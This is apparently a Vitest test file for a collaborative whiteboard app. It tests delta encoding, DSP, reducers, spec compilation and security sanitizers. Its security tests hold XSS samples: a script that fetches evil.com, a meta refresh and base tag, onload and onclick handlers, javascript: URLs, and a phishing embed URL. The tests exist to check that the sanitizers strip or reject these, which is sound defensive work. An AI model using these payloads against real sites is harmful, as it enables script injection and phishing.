import { describe, expect, it } from 'vitest';
import { boardReducer, createInitialHistory } from '../domain/boardReducer';
import {
  decodeTransformDeltas,
  encodeTransformDeltas,
  type QuantizedNodeTransform,
} from '../domain/deltaBitpack';
import {
  applyBrickwallLimiterAndLufs,
  convertSampleRateDeterministic,
  encodeWavPcm16,
  PIPELINE_SAMPLE_RATE,
  processHighPassAndSuppressor,
} from '../domain/dspOffline';
import { NetworkInterestGrid } from '../domain/interestGrid';
import { parseBoardDocument } from '../domain/schemas';
import {
  extractAgentMentions,
  isAllowedLocalEmbedUrl,
  sanitizeMockupHtml,
  sanitizeSvgText,
  stripStealthUnicode,
} from '../domain/security';
import { createSeedBoard } from '../domain/seedBoard';
import { compileBoardToSpec, exportBoardToSvg } from '../domain/specCompiler';
import { asClusterId, asEdgeId, asNodeId, asTimestampMs } from '../domain/types';

describe('Delta Bitpacking & Quantization', () => {
  it('roundtrips small int8 deltas and large int16 absolute moves within quantization epsilon', () => {
    const baseline: QuantizedNodeTransform[] = [
      { nodeIndex: 0, x: 12.25, y: -44.5, radius: 24 },
      { nodeIndex: 1, x: 300.0, y: 120.75, radius: 18 },
    ];
    const next: QuantizedNodeTransform[] = [
      { nodeIndex: 0, x: 14.5, y: -44.5, radius: 24 }, // small dx (int8)
      { nodeIndex: 1, x: -910.25, y: 812.0, radius: 32 }, // large jump (int16) + radius change
      { nodeIndex: 2, x: 0.0, y: 64.25, radius: 20 }, // new node
    ];

    const pkt = encodeTransformDeltas(baseline, next);
    const decoded = decodeTransformDeltas(baseline, pkt);
    expect(decoded).toEqual(next);
  });

  it('rejects corrupted or truncated delta packets', () => {
    expect(() => decodeTransformDeltas([], new Uint8Array([0x00, 0x01]))).toThrow();
    expect(() => decodeTransformDeltas([], new Uint8Array([0x99, 0x01, 0x00, 0x00]))).toThrow();
  });
});

describe('Network Relevancy / Interest Grid', () => {
  it('filters nodes strictly by interest region and updates cleanly on move/remove', () => {
    const grid = new NetworkInterestGrid(256);
    const nearId = asNodeId('near');
    const farId = asNodeId('far');

    grid.upsert({ id: nearId, position: { x: 80, y: -40 } });
    grid.upsert({ id: farId, position: { x: 3200, y: -2400 } });

    const inView = grid.queryRelevantIds({
      center: { x: 0, y: 0 },
      halfWidth: 300,
      halfHeight: 300,
    });
    expect(inView.has(nearId)).toBe(true);
    expect(inView.has(farId)).toBe(false);

    // Move far node into interest region
    grid.upsert({ id: farId, position: { x: 120, y: 90 } });
    const afterMove = grid.queryRelevantIds({
      center: { x: 0, y: 0 },
      halfWidth: 300,
      halfHeight: 300,
    });
    expect(afterMove.has(farId)).toBe(true);

    grid.remove(nearId);
    expect(grid.trackedCount).toBe(1);
  });
});

describe('Board Reducer, Undo/Redo & Schema Boundaries', () => {
  it('supports undo/redo and prevents invalid self-loop edges', () => {
    const seed = createSeedBoard();
    let state = createInitialHistory(seed);
    const initialCount = state.present.nodes.length;

    const customId = asNodeId('thought-custom-1');
    const now = asTimestampMs(Date.now());
    state = boardReducer(state, {
      type: 'UPSERT_NODE',
      node: {
        id: customId,
        kind: 'thought_card',
        title: 'Shader Budget',
        content: 'Keep PBR texture taps <= 4 per fragment.',
        clusterId: asClusterId('decisions'),
        position: { x: 50, y: 50 },
        radius: 18,
        createdBy: 'prompter',
        createdAt: now,
        updatedAt: now,
        tags: ['shader'],
      },
    });
    expect(state.present.nodes.length).toBe(initialCount + 1);

    // Reject self-loop edge
    const edgeCountBefore = state.present.edges.length;
    state = boardReducer(state, {
      type: 'UPSERT_EDGE',
      edge: {
        id: asEdgeId('bad-self'),
        source: customId,
        target: customId,
        label: 'invalid',
        kind: 'reasoning',
        weight: 1,
      },
    });
    expect(state.present.edges.length).toBe(edgeCountBefore);

    // Undo and Redo
    state = boardReducer(state, { type: 'UNDO' });
    expect(state.present.nodes.length).toBe(initialCount);
    state = boardReducer(state, { type: 'REDO' });
    expect(state.present.nodes.length).toBe(initialCount + 1);
  });

  it('roundtrips createSeedBoard through JSON serialization and Zod boundary schema cleanly', () => {
    const seed = createSeedBoard();
    const parsed = parseBoardDocument(JSON.parse(JSON.stringify(seed)));
    expect(parsed.ok).toBe(true);
    if (parsed.ok) {
      expect(parsed.value.nodes.length).toBe(seed.nodes.length);
      expect(parsed.value.edges.length).toBe(seed.edges.length);
    }
  });

  it('rejects untrusted external payloads with invalid image URLs', () => {
    const bad = parseBoardDocument({
      version: 1,
      boardId: 'b1',
      name: 'Test',
      nodes: [
        {
          id: 'n1',
          kind: 'image_artifact',
          title: 'Bad',
          clusterId: 'ref',
          position: { x: 0, y: 0 },
          radius: 20,
          createdBy: 'agent',
          createdAt: 1,
          updatedAt: 1,
          tags: [],
          imageUrl: 'javascript:alert(1)',
          caption: '',
          aspectRatio: 1.5,
        },
      ],
      edges: [],
      comments: [],
    });
    expect(bad.ok).toBe(false);
  });
});

describe('Offline DSP Buffer Verification (HPF, Limiter, SRC, WAV, Latency)', () => {
  it('verifies zero NaNs, zero clipping, DC removal, accurate SRC, clean WAV header, and sub-budget latency', () => {
    // 1. High-pass + noise suppressor removes DC offset
    const dcInput = new Float32Array(4800).fill(0.5);
    const cleaned = processHighPassAndSuppressor(dcInput, PIPELINE_SAMPLE_RATE, 80, 0.02);
    expect(Math.abs(cleaned[cleaned.length - 1] ?? 1)).toBeLessThan(0.01);

    // 2. Brickwall limiter prevents clipping (> 0 dBFS) and produces valid LUFS
    const hotMix = new Float32Array(4800);
    for (let i = 0; i < hotMix.length; i++) {
      hotMix[i] = 2.4 * Math.sin((2 * Math.PI * 440 * i) / PIPELINE_SAMPLE_RATE);
    }
    const start = performance.now();
    const { output, peakDbfs, momentaryLufs } = applyBrickwallLimiterAndLufs(hotMix, PIPELINE_SAMPLE_RATE);
    const elapsedMs = performance.now() - start;

    for (let i = 0; i < output.length; i++) {
      const s = output[i]!;
      expect(Number.isFinite(s)).toBe(true);
      expect(Math.abs(s)).toBeLessThanOrEqual(0.99);
    }
    expect(peakDbfs).toBeLessThan(0);
    expect(Number.isFinite(momentaryLufs)).toBe(true);
    // 100ms of audio processed well under real-time budget
    expect(elapsedMs).toBeLessThan(50);

    // 3. Deterministic sample-rate conversion 48 kHz -> 44.1 kHz
    const src48 = hotMix.slice(0, 480);
    const dst44 = convertSampleRateDeterministic(src48, 48_000, 44_100);
    expect(dst44.length).toBe(441);

    // 4. Clean 44-byte WAV RIFF/WAVE PCM16 header
    const wav = encodeWavPcm16(output, PIPELINE_SAMPLE_RATE);
    expect(String.fromCharCode(...wav.slice(0, 4))).toBe('RIFF');
    expect(String.fromCharCode(...wav.slice(8, 12))).toBe('WAVE');
    expect(String.fromCharCode(...wav.slice(36, 40))).toBe('data');
    expect(wav.byteLength).toBe(44 + output.length * 2);
  });
});

describe('Phase A Security Hardening, Spec Compiler & Group Reducer', () => {
  it('sanitizes mockup HTML with strict CSP and strips active/exfil vectors', () => {
    const hostile =
      '<html><head><base href="https://evil.com"><meta http-equiv="refresh" content="0;url=https://evil.com"></head>' +
      '<body onload="alert(1)"><script>fetch("https://evil.com")</script><div>Safe\u202E</div></body></html>';
    const clean = sanitizeMockupHtml(hostile, true);
    expect(clean).toContain("default-src 'none'");
    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/<base/i);
    expect(clean).not.toMatch(/http-equiv=["']?refresh/i);
    expect(clean).not.toMatch(/onload=/i);
    expect(clean).not.toContain('\u202E');
    expect(clean).toContain('Safe');
  });

  it('enforces localhost-only live embeds, strips stealth Unicode, sanitizes SVGs, and extracts @mentions', () => {
    expect(isAllowedLocalEmbedUrl('http://localhost:3000/app')).toBe(true);
    expect(isAllowedLocalEmbedUrl('http://127.0.0.1:5173')).toBe(true);
    expect(isAllowedLocalEmbedUrl('https://evil.example.com')).toBe(false);
    expect(isAllowedLocalEmbedUrl('javascript:alert(1)')).toBe(false);

    expect(stripStealthUnicode('Hello\u200B\u202E\u{E0041}World')).toBe('HelloWorld');

    const cleanSvg = sanitizeSvgText(
      '<svg><script>alert(1)</script><foreignObject>bad</foreignObject><a xlink:href="javascript:x" onclick="y">ok</a></svg>',
    );
    expect(cleanSvg).not.toMatch(/<script/i);
    expect(cleanSvg).not.toMatch(/foreignObject/i);
    expect(cleanSvg).not.toMatch(/onclick=/i);
    expect(cleanSvg).not.toMatch(/javascript:/i);

    expect(extractAgentMentions('Hey @claude and @gpt please check with @GEMINI')).toEqual([
      'claude',
      'chatgpt',
      'gemini',
    ]);
  });

  it('rejects non-localhost live_embed URLs at the Zod schema boundary', () => {
    const base = {
      version: 1,
      boardId: 'b-embed',
      name: 'Embed Test',
      edges: [],
      comments: [],
    };
    const good = parseBoardDocument({
      ...base,
      nodes: [
        {
          id: 'e1',
          kind: 'live_embed',
          title: 'Local Dev',
          clusterId: 'reference',
          position: { x: 0, y: 0 },
          radius: 20,
          createdBy: 'prompter',
          createdAt: 1,
          updatedAt: 1,
          tags: [],
          embedUrl: 'http://localhost:3000',
        },
      ],
    });
    expect(good.ok).toBe(true);

    const bad = parseBoardDocument({
      ...base,
      nodes: [
        {
          id: 'e2',
          kind: 'live_embed',
          title: 'Remote Evil',
          clusterId: 'reference',
          position: { x: 0, y: 0 },
          radius: 20,
          createdBy: 'prompter',
          createdAt: 1,
          updatedAt: 1,
          tags: [],
          embedUrl: 'https://evil.example.com/phish',
        },
      ],
    });
    expect(bad.ok).toBe(false);
  });

  it('compiles board into executable SPEC.md + TASKS.json and standalone vector SVG', () => {
    const seed = createSeedBoard();
    const { markdown, tasksJson } = compileBoardToSpec(seed);
    expect(markdown).toContain('## 1. Vision & Brainstorm Notes');
    expect(markdown).toContain('## 2. Locked Brain-Dive Decisions');
    expect(markdown).toContain('## 4. Visual Mockups, 3D Models & Review Pins');
    const parsedTasks = JSON.parse(tasksJson) as { boardId: string; tasks: unknown[] };
    expect(parsedTasks.boardId).toBe(seed.boardId);
    expect(parsedTasks.tasks.length).toBeGreaterThan(0);

    const svg = exportBoardToSvg(seed);
    expect(svg.startsWith('<svg ')).toBe(true);
    expect(svg).toContain('viewBox=');
    expect(svg.endsWith('</svg>')).toBe(true);
  });

  it('supports atomic MOVE_NODES_DELTA and DELETE_NODES with clean Undo/Redo', () => {
    const seed = createSeedBoard();
    let state = createInitialHistory(seed);
    const first = state.present.nodes[0]!;
    const second = state.present.nodes[1]!;

    state = boardReducer(state, {
      type: 'MOVE_NODES_DELTA',
      moves: [
        { nodeId: first.id, position: { x: first.position.x + 100, y: first.position.y + 50 } },
        { nodeId: second.id, position: { x: second.position.x + 100, y: second.position.y + 50 } },
      ],
      recordHistory: true,
    });
    expect(state.present.nodes[0]!.position.x).toBe(first.position.x + 100);
    expect(state.present.nodes[1]!.position.y).toBe(second.position.y + 50);

    const countBefore = state.present.nodes.length;
    state = boardReducer(state, { type: 'DELETE_NODES', nodeIds: [first.id, second.id] });
    expect(state.present.nodes.length).toBe(countBefore - 2);

    state = boardReducer(state, { type: 'UNDO' });
    expect(state.present.nodes.length).toBe(countBefore);
  });

  it('supports Collective Hive Mind reducer state, consensus voting, and SPEC compilation', () => {
    const seed = createSeedBoard();
    let state = createInitialHistory(seed);
    const nodeId = seed.nodes[0]!.id;

    state = boardReducer(state, {
      type: 'UPDATE_HIVE_DIRECTIVE',
      goal: 'Align Claude, ChatGPT & Gemini on v2 HUD',
      phase: 'converging',
    });
    expect(state.present.hive?.phase).toBe('converging');
    expect(state.present.hive?.goal).toContain('Align Claude');

    state = boardReducer(state, {
      type: 'UPSERT_HIVE_MEMORY',
      fact: {
        id: 'mem-test-1',
        fact: 'Zero blocking locks in audio callback',
        addedBy: 'Claude',
        provider: 'claude',
        pinned: true,
        votes: 2,
        createdAt: 1000,
      },
    });
    state = boardReducer(state, {
      type: 'CAST_HIVE_VOTE',
      vote: {
        nodeId,
        voterId: 'claude-1',
        voterName: 'Claude',
        provider: 'claude',
        stance: 'endorse',
        updatedAt: 1001,
      },
    });
    // Replacing same voter updates stance instead of duplicating
    state = boardReducer(state, {
      type: 'CAST_HIVE_VOTE',
      vote: {
        nodeId,
        voterId: 'claude-1',
        voterName: 'Claude',
        provider: 'claude',
        stance: 'challenge',
        updatedAt: 1002,
      },
    });
    const voterVotes = state.present.hive?.votes.filter((v) => v.voterId === 'claude-1') ?? [];
    expect(voterVotes).toHaveLength(1);
    expect(voterVotes[0]!.stance).toBe('challenge');

    const { markdown } = compileBoardToSpec(state.present);
    expect(markdown).toContain('## 0. Collective Hive Memory (Locked Axioms)');
    expect(markdown).toContain('Zero blocking locks in audio callback');
    expect(markdown).toContain('### Swarm Task Ledger');
  });
});
